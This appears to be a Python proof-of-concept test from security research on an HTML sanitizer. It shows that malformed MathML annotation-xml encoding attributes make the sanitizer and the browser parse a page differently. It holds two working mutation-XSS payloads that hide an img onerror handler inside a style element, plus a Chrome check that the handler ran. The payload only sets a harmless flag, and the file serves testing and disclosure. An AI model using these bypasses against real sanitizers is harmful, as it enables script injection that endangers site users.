"""B2 / A1: MathML annotation-xml integration-point test differs from WHATWG (browser compares the raw attribute value
ASCII case-insensitively, no trimming; with duplicate attributes the FIRST one counts).
The gate treats these as HTML integration points, so a <style> child is HTML raw text for the gate, but a MathML
element holding markup in the browser: the <img onerror> breaks out and runs."""
import os
from _gate import show, tree
HEAD = '<!doctype html><html><head><meta charset="utf-8"><title>t</title></head><body>'
J = 'document.body.dataset.pwned=1'
cases = {
    "encoding_with_space": f'<math><annotation-xml encoding=" text/html"><style><img src=x onerror={J}></style></annotation-xml></math>',
    "encoding_duplicate_attr": f'<math><annotation-xml encoding="x" encoding="text/html"><style><img src=x onerror={J}></style></annotation-xml></math>',
}
for k, v in cases.items():
    page = HEAD + v + '</body></html>'
    show(k, page)
    if not os.environ.get("NOCHROME"):
        from _chrome import run
        print("   chrome handler ran:", run(page)["pwned"])
